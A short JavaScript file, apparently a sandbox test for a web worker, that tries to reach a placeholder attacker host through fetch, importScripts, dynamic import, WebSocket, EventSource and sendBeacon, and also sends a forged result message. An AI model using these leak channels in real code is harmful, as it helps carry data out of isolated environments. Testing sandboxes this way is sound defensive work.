// Sends something to a host of the attacker.
const LEAK = 'OTHER/leak'
const attempt = (name, work) => {
  try {
    work()
  } catch {}
  console.log(`tried ${name}`)
}
attempt('fetch', () => void fetch(`${LEAK}?fetch`, { mode: 'no-cors' }).catch(() => {}))
attempt('code of another host', () => importScripts(`${LEAK}?script`))
attempt('import', () => void import(`${LEAK}?import`).catch(() => {}))
attempt('a socket', () => new WebSocket(`${LEAK}?socket`.replace('http', 'ws')))
attempt('server events', () => new EventSource(`${LEAK}?events`))
attempt('a beacon', () => navigator.sendBeacon(`${LEAK}?beacon`, 'x'))
attempt('a word to the page', () => new BroadcastChannel('dvara').postMessage('hello'))
attempt('a made-up result', () => postMessage({ id: 1, ready: true, results: 'x' }))
const start = Date.now()
while (Date.now() - start < 1000);
console.log('DONE')
